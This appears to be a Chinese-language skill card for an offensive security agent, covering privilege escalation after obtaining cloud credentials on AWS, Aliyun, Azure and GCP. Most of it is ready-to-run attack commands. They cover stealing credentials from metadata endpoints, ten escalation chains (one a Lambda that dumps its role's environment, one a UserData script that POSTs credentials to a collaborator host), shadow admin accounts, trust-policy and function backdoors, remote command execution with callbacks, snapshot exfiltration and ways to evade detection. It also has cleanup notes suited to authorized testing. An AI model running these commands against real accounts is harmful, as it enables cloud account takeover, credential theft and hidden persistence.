---
name: cloud-iam-privesc
aliases: ["拿到AK之后怎么提权", "元数据能通先看身份", "这凭据能不能加管理员", "云上主机能下命令吗"]
description: >-
  拿到云凭据（AK/SK、STS、SA token、CI OIDC、元数据）之后用。触发：`aws sts get-caller-identity` 有回、
  `aliyun sts GetCallerIdentity` 有回、env 里有 `AWS_*` / `ALIBABA_CLOUD_*` / `TENCENTCLOUD_*`、
  `~/.aws/credentials` 或 `~/.aliyun/config.json` 可读、169.254.169.254 / 100.100.100.200 可达。
  产出：身份归属、可提权路径、云上主机命令执行、可持续回访的账号或密钥。
group: nonweb
chain_stage: ③ 边界突破·云身份面
absorbed:
  - cloud-metadata-harvesting / aws-iam-privesc / aliyun-pentesting / cloud-aksk-exploit / cloud-iam-deep
  - aws-iam-privesc 的 Top 10 高频提权路径
  - 云侧持久化（新建密钥 / 新建账号 / 改信任策略 / 改函数代码）
  - hunt-cloud-misconfig
  - offensive-cloud
version: 1.0.0
---

# 云 IAM 提权（身份确认 → 权限枚举 → 最短链 → 持久化）

## 一、触发信号
- 凭据面：`~/.aws/credentials`、`~/.aliyun/config.json`、`~/.config/gcloud/`、`~/.azure/`、`.env` 里出现 `AKID` / `LTAI` / `AKIA` / `SecretAccessKey` / `Zxcvbn` 式高熵串。
- 环境面：`env | grep -iE 'AWS_|ALIBABA|TENCENT|AZURE|GOOGLE'` 命中 `ACCESS_KEY` / `SECRET` / `SESSION_TOKEN` / `ROLE_ARN`。
- 元数据面：`169.254.169.254`（AWS/Azure）、`100.100.100.200`（阿里云）、`metadata.tencentyun.com`（腾讯云）、`metadata.google.internal` 可达。
- 容器/CI 面：`/var/run/secrets/eks.amazonaws.com/serviceaccount/token`、`AWS_WEB_IDENTITY_TOKEN_FILE`、`ACTIONS_ID_TOKEN_REQUEST_URL`。
- 侦察面：对象存储桶列目录成功、`acs:ram::<uid>:role/` 出现在前端 JS 或泄露的配置里。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 凭据有效 **且** 已用提权链拿到更高权限并落证据 | 三项齐：身份回显（Arn/UserId）、提权后的新权限证明（新策略生效或新资源可读）、动作留痕 |
| `unverified` | 凭据有效、权限枚举完成，未提权也未触达数据 | 有身份无成果 |
| `hint` | 只发现凭据特征串或元数据端点可达，未验证有效性 | 记"疑似云凭据" |
| `false-positive` | `InvalidClientTokenId` / `InvalidAccessKeyId`（凭据本身无效）、蜜罐式假 AK、只能读 `GetCallerIdentity` 的空壳号 | 身份都不成立即判假 |

硬门槛：**凭据有效 ≠ 有权限**。`AccessDenied` 说明凭据活着但没这个权限，必须继续枚举；`InvalidClientTokenId` 才是凭据无效。两者不能混。
## 三、命令
### 3.1 身份确认（先钉死"我是谁、在哪个账号"）
```bash
# AWS
export AWS_ACCESS_KEY_ID=<AK> AWS_SECRET_ACCESS_KEY=<SK> AWS_SESSION_TOKEN=<STS>
aws sts get-caller-identity                      # Arn / UserId / Account
aws configure list                               # 当前生效的 profile 与来源
# 阿里云
aliyun configure set --profile p1 --mode AK --access-key-id <AK> --access-key-secret <SK> --region cn-hangzhou
aliyun sts GetCallerIdentity                     # AccountId / Arn / RoleId
aliyun ram GetUser                               # 当前用户详情
# 腾讯云 / GCP / Azure
tccli sts GetCallerIdentity
gcloud auth list && gcloud config list
az account show
# 元数据（在云主机/容器里直接拿临时凭据）
curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" -o /tmp/t
curl -s -H "X-aws-ec2-metadata-token: $(cat /tmp/t)" http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://100.100.100.200/latest/meta-data/ram/security-credentials/
curl -s http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```
### 3.2 权限枚举（把"能做什么"拉成一张表）
```bash
# AWS：三个来源全拉（用户直挂 / 组继承 / 角色）
aws iam list-attached-user-policies --user-name <USER>
aws iam list-user-policies --user-name <USER>
aws iam list-groups-for-user --user-name <USER>
aws iam get-account-authorization-details > /tmp/authz.json && jq '.Policies|length' /tmp/authz.json
aws iam list-roles --query 'Roles[].[RoleName,Arn]' --output text | head -30
for r in $(aws iam list-roles --query 'Roles[].RoleName' --output text); do
  echo "== $r"; aws iam get-role --role-name $r --query 'Role.AssumeRolePolicyDocument'
done
# 有 SimulatePrincipalPolicy 就直接问"我能干什么"
aws iam simulate-principal-policy --policy-source-arn <MY_ARN> --action-names '*' 2>/dev/null | head -20
# 没权限时的暴力探测（逐 API 试，看 AccessDenied 与否）
pip install enumerate-iam && enumerate-iam --access-key <AK> --secret-key <SK>
pacu                                      # 交互式：whoami → iam__enum_permissions → iam__privesc_scan
# 阿里云
aliyun ram ListPoliciesForUser --UserName <USER>
aliyun ram ListAccessKeys --UserName <USER>
aliyun ram ListUsers && aliyun ram ListRoles
aliyun ram ListPolicies --PolicyType System --output cols=PolicyName
```
判据：策略文档里出现 `"Action":"*"`、`"Resource":"*"`、`iam:*`、`ram:*`、`sts:AssumeRole`、`PassRole` 任一，就是可升级点；`enumerate-iam` 输出里任何一条 `SUCCESS` 都要单独记。
### 3.3 十条提权最短链（按投入产出排序，AWS 为主，右侧给阿里云对应物）
| # | AWS 所需权限 | 一步动作 | 阿里云对应 |
|---|---|---|---|
| 1 | `iam:CreatePolicyVersion` | 建新版本并设默认：`aws iam create-policy-version --policy-arn <ARN> --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' --set-as-default` | `ram CreatePolicyVersion --SetAsDefault true` |
| 2 | `iam:AttachUserPolicy` | `aws iam attach-user-policy --user-name <USER> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess` | `ram AttachPolicyToUser --PolicyType System --PolicyName AdministratorAccess` |
| 3 | `iam:PassRole` + `lambda:CreateFunction` + `InvokeFunction` | 建函数绑高权角色，返回值里带 env | `fc CreateFunction` + `InvokeFunction` |
| 4 | `iam:PassRole` + `ec2:RunInstances` | UserData 里读 IMDS 把角色凭据 POST 回来 | `ecs RunInstances` + UserData |
| 5 | `iam:PassRole` + `ecs:RegisterTaskDefinition` + `RunTask` | 恶意任务定义，从 `169.254.170.2` 取任务角色 | `ack`/`eci` 等价路径 |
| 6 | `iam:PassRole` + `cloudformation:CreateStack` | 模板里建 Admin 用户，由 CF 角色执行 | `ros CreateStack` |
| 7 | `iam:CreateAccessKey` | 给高权用户建密钥（满 2 个先删一个） | `ram CreateAccessKey` |
| 8 | `sts:AssumeRole`（信任策略宽） | 直接假冒：`aws sts assume-role --role-arn <ARN> --role-session-name x` | `sts AssumeRole --RoleArn acs:ram::<uid>:role/<n>` |
| 9 | `iam:PassRole` + `glue:CreateJob` | Glue 跑脚本反弹 | — |
| 10 | `lambda:UpdateFunctionCode` | 改已有函数代码（被事件触发即执行） | `fc UpdateFunction` |

关键三条的落地命令：
```bash
# #3 PassRole + Lambda：不依赖出网，返回值直接泄露
cat > steal.py <<'EOF'
def handler(e, c):
    import os
    return {'env': dict(os.environ)}
EOF
zip -q steal.zip steal.py
aws lambda create-function --function-name privesc --runtime python3.9 \
  --role <TARGET_ROLE_ARN> --handler steal.handler --zip-file fileb://steal.zip
aws lambda invoke --function-name privesc /tmp/out.json && cat /tmp/out.json
# #4 PassRole + EC2：从实例内取角色凭据再外发
aws ec2 run-instances --image-id <AMI> --instance-type t3.micro \
  --iam-instance-profile Name=<PROFILE> --user-data '#!/bin/bash
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE> | curl -s -X POST -d @- http://<COLLAB>/c'
# #8 宽信任策略的角色（Principal: "*"）
aws iam get-role --role-name <ROLE> --query 'Role.AssumeRolePolicyDocument.Statement[?Principal=="*"]'
aws sts assume-role --role-arn <ROLE_ARN> --role-session-name own
```
### 3.4 持久化（提权之后才做，且要能被清理）
```bash
# 新建密钥（最快、最隐蔽）
aws iam create-access-key --user-name <USER>
aliyun ram CreateAccessKey --UserName <USER>
# 新建影子账号 + 给管理员（比改密码更稳）
aws iam create-user --user-name svc-bak
aws iam attach-user-policy --user-name svc-bak --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-login-profile --user-name svc-bak --password '<PASS>' --password-reset-required
aliyun ram CreateUser --UserName svc-bak && aliyun ram AttachPolicyToUser --PolicyType System \
  --PolicyName AdministratorAccess --UserName svc-bak
# 改角色信任策略，加自己的账号（跨账号长期回访）
aws iam update-assume-role-policy --role-name <ROLE> --policy-document file://trust.json
# trust.json 里加 {"Effect":"Allow","Principal":{"AWS":"arn:aws:iam::<MY>:root"},"Action":"sts:AssumeRole"}
# 函数代码后门（被事件触发，不用你回连）
aws lambda update-function-code --function-name <FN> --zip-file fileb://backdoor.zip
```
判据：新身份能独立 `get-caller-identity` 且 `simulate-principal-policy` 显示 `allowed`；或 `assume-role` 从外部账号成功。留痕里必须写"用了哪条、在哪建的、怎么删"。
### 3.5 云上主机命令执行（把云身份换成主机 shell，`<TARGET>` 在此卡指目标实例/资源 ID）
```bash
# 阿里云：有 ecs:RunCommand 就是直接执行（无需登录主机）
aliyun ecs RunCommand --Type RunShellScript --InstanceId.1 <TARGET> \
  --CommandContent 'id; hostname; curl -s http://<COLLAB>/e?h=$(hostname)'
# AWS：SSM 已注册的实例直接跑
aws ssm send-command --instance-ids <TARGET> --document-name "AWS-RunShellScript" \
  --parameters 'commands=["id","curl -s http://<COLLAB>/e"]'
aws ssm list-command-invocations --command-id <CMD_ID> --details
# 有 ec2:GetPasswordData + 对应密钥对私钥 → 解密 Windows 初始口令
aws ec2 get-password-data --instance-id <TARGET> --priv-launch-key key.pem
```
### 补充：hunt-cloud-misconfig 的可执行细节

**匿名桶与 Firebase（不碰目标主机，只碰公开面）**

```bash
aws s3 ls s3://<bucket> --no-sign-request
for n in <TARGET> <TARGET>-backup <TARGET>-assets <TARGET>-prod <TARGET>-staging; do
  printf '%-24s ' "$n"; curl -s -o /dev/null -w '%{http_code}\n' "https://$n.s3.amazonaws.com/"
done
curl -s "https://<TARGET>.firebaseio.com/.json"                                  # 读
curl -s -X PUT "https://<TARGET>.firebaseio.com/probe.json" -d '"tgs-marker"'   # 写（只写一个唯一 marker）
```

**CloudWatch RUM → 匿名 Cognito 凭据（2024–2026 新面，前端就能读到入口）**

```bash
grep -REn "cwr\(['\"]init['\"]|from\s+['\"]aws-rum-web['\"]|new\s+AwsRum\(" .
grep -ErohE "identityPoolId['\"]?\s*[:=]\s*['\"]([a-z]{2}-[a-z]+-[0-9]+:[0-9a-f-]{36})['\"]" .
grep -ErohE "guestRoleArn['\"]?\s*[:=]\s*['\"]arn:aws:iam::[0-9]{12}:role/[A-Za-z0-9._/-]+['\"]" .
grep -ErohE "dataplane\.rum\.[a-z0-9-]+\.amazonaws\.com" .
# 拿到 identityPoolId 之后，任何人不用认证就能换 STS：
aws cognito-identity get-id --identity-pool-id "us-east-1:<POOL_UUID>" --region us-east-1 --no-sign-request
aws cognito-identity get-credentials-for-identity --identity-id "us-east-1:<RETURNED_UUID>" --region us-east-1 --no-sign-request
aws sts get-caller-identity && enumerate-iam --access-key <AK> --secret-key <SK>
```

- 严重度分档：`guestRoleArn` 通配（`*:*` 或多服务） = Critical（匿名全 AWS 面）；含 `cognito-identity:*` 或 `iam:PassRole` = High（提权原语）；只有 `rum:PutRumEvents` 且资源级限定 = informational（本来就是这么配的）。
- 同一套 `put-rum-events` 还能当**外带通道**（无需 S3 写权限）：`--user-details '{"userId":"<base64 数据>"}'` 或 `type: com.amazon.rum.custom_event` 的 `details` 字段。
- 自托管 `cwr.js` 落在可接管子域 = 9.8：全客户页面的持久脚本，见 `asset-family-expansion` 的接管判据。

**本地复现云链（不碰真云，先把提权脚本跑通）**

```bash
docker run -d --name lab-localstack -p 14566:4566 localstack/localstack:3.0   # 4.x 需 Pro，钉 3.0
export AWS_REQUEST_CHECKSUM_CALCULATION=when_required AWS_RESPONSE_CHECKSUM_VALIDATION=when_required
export AWS_ENDPOINT_URL=http://localhost:14566 AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test AWS_DEFAULT_REGION=us-east-1
```

少了上面两个 checksum 变量，awscli ≥2.30 打 LocalStack 3.0 会报 `InvalidRequest`（`aws s3 cp/sync` 全失败）。

**判据（别把 recon 当洞）**：公开桶里只有静态资源/公共 app config = informational，要 PII/密钥/源码/客户数据才算；`169.254.169.254` 从**外部**能访问是另一类问题，SSRF 才是打元数据的桥（转 `inject/ssrf`）；「可写桶」必须写唯一 marker 并从干净会话读回。

### 补充：offensive-cloud 的可执行细节

**Azure（拿到 Entra 账号之后的主线）**

```bash
az account show; az ad signed-in-user show
az role assignment list --all --assignee $(az ad signed-in-user show --query id -o tsv)
az rest --method GET --uri "https://graph.microsoft.com/v1.0/me"
curl -s -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# 提权：App Registration 的 owner → 给自己加 secret/cert → 铸 app-only token（拿应用的全部权限）
az ad app credential reset --id <APP_ID> --append
# 数据面三把钥匙
az storage account keys list -g <RG> -n <SA>; az keyvault secret show --vault-name <KV> -n <NAME>
az cosmosdb keys list -g <RG> -n <ACCT>; az sql server ad-admin create -g <RG> -s <SRV> -u <ME> -i <OBJ_ID>
roadrecon auth -u <USER> -p <PASS> && roadrecon gather && roadrecon gui
azurehound list -u <USER> -p <PASS> --tenant <TENANT>.onmicrosoft.com
```

- Azure 的高价值角色集中在两个：**App Registration owner**（加凭据 = 应用权限全给）与 **Privileged Authentication Administrator**（可重置 Global Admin 的 MFA/口令）；Conditional Access 里把自己加的 service principal 塞进 trusted locations/exclusions 是常见持久化。

**GCP（actAs 是主链）**

```bash
gcloud auth list; gcloud projects list; gcloud projects get-iam-policy $(gcloud config get-value project)
gcloud iam service-accounts get-iam-policy <SA_EMAIL>        # 找 ServiceAccountTokenCreator / serviceAccountUser
python gcp_scanner.py -k gcp.json -o out/                    # 全量枚举
gcloud storage ls; gsutil iam get gs://<BUCKET>
gcloud secrets versions access latest --secret=<NAME>
gcloud organizations list; gcloud resource-manager folders list --organization <ID>
gcloud projects list --filter="parent.id=<FOLDER_ID>"        # 从 folder 往兄弟项目横移
```

- 两条经典链：`iam.serviceAccountUser` + `compute.instances.create`（把 SA 挂到新 VM，从 IMDS 取该 SA 的 token）；`cloudfunctions.functions.create` + actAs（函数里以目标 SA 身份跑）。

**AWS 补三条本卡没写的**：`iam:CreateLoginProfile` 给「尚无控制台密码」的用户设密码 → 直接进控制台；跨账号信任检索 `aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument!=null]'` 再 grep 自己账号，有 Organizations 权限就 `aws organizations list-accounts` 走组织面；**快照外带**（绕过主机层护栏）`aws ec2 modify-snapshot-attribute --snapshot-id <SNAP> --attribute createVolumePermission --create-volume-permission "Add=[{UserId=<MY_ACCT>}]"`、RDS 用 `modify-db-snapshot-attribute --attribute-name restore --values-to-add <MY_ACCT>`，再挂到自己账号离线读。参数仓库常直接给明文：`aws ssm get-parameters-by-path --path / --recursive --with-decryption`。

**CI/CD OIDC 是最高性价比的横向**：信任策略里 `"token.actions.githubusercontent.com:sub": "repo:org/*"` 这种通配 = 该组织任意仓库（含攻击者能开 PR 的 fork/新仓库）都能 assume，直接换云凭据。

**检测盲点（写报告时说明为什么没被发现）**：VPC Flow Logs 只收 IP 流量，控制面 API 调用只有 CloudTrail 记；EventBridge 规则触发自有 Lambda、以及把 AWS Config 的 delivery channel 改指向自己的桶，都是低噪声持久化面。

## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 云上主机执行（RunCommand / SSM / UserData） | 主机后渗透、找应用凭据 | `host-post-exploit` |
| 对象存储全量读写 | 拖数据资产，统计实际条数 | `exfil` |
| 数据库/中间件凭据（RDS 白名单、Redis） | 直连取数据 | `unauth-exploit` 等价打法、`api-data-exfil` |
| 镜像仓库凭据 | 拉私有镜像找源码与密钥 | `source-leak-git-env` |
| K8s 集群凭据（ACK/EKS） | 打 apiserver/kubelet/etcd | `k8s-container-escape` |
| 统一身份（SSO / 目录服务） | 接管整个云账号 | `oauth-saml-sso`、`account-takeover-chain` |
## 五、常见假阴性（这几条最容易判成"没权限/打不动"）
1. **把 `AccessDenied` 当凭据无效**：`AccessDenied` / `Forbidden.RAM` 说明凭据活着、只是缺这个权限，继续枚举其它 API；`InvalidClientTokenId` / `InvalidAccessKeyId` 才是凭据死。两者结论完全相反。
2. **IMDSv2 只发 GET**：必须 `PUT /latest/api/token` 拿 token 再带 `X-aws-ec2-metadata-token`，无 token 的 GET 回 401，容易被判"元数据被关"。
3. **STS 过期当无权限**：`ExpiredToken` / `SecurityTokenExpired` 是过期，用刷新流程重新取；不要在这一步下结论。
4. **只枚举 user 不枚举 role**：真实环境提权大头在角色与信任策略上（#8）。`list-roles` + 逐个 `get-role` 的信任策略必须跑。
5. **区域写错**：阿里云不写 `--region` 会 `InvalidRegionId`，AWS 用错 region 会报资源不存在。先把 region 与账号钉死再枚举。
6. **没有 `SimulatePrincipalPolicy` 就判"查不了权限"**：用 `enumerate-iam` 逐 API 试，靠 200/`AccessDenied` 的差异反推，比模拟接口更准。
## 六、清理与留痕
- 撤持久化：`aws iam delete-access-key --access-key-id <ID>`、`aws iam detach-user-policy` + `delete-user`、`update-assume-role-policy` 回滚到操作前保存的原文；阿里云 `ram DeleteAccessKey` / `DeleteUser`。
- 回滚策略版本：`aws iam set-default-policy-version --policy-arn <ARN> --version-id <OLD>`，并把新建的版本 `delete-policy-version`。
- 撤函数后门：`aws lambda update-function-code` 回原包（操作前先 `get-function --query Code.Location` 备份）。
- 停用临时凭据：把 STS 会话列入报告，建议客户按 session name 撤销。
- 留痕四件套：身份（Arn/AccountId 原文）、用到的链（编号 + 命令）、提权后的权限证据、清理动作。落 `runs/cloud-<account>.md`；凭据明文只进本机凭据库，不进仓库。
## 七、与相邻卡的分工
本卡只做"云身份这一层"：确认身份、枚举权限、走最短链、留可持续回访。云主机落地后的翻文件与提权交 `host-post-exploit`；K8s 控制面交 `k8s-container-escape`；对象存储与数据库的数据成果交 `exfil` 与 `api-data-exfil`；SSO/目录层的账号接管交 `oauth-saml-sso`。元数据端点的抓取细节在 cloud-metadata-harvesting，本卡只用它的结论，不重复展开 SSRF 侧。
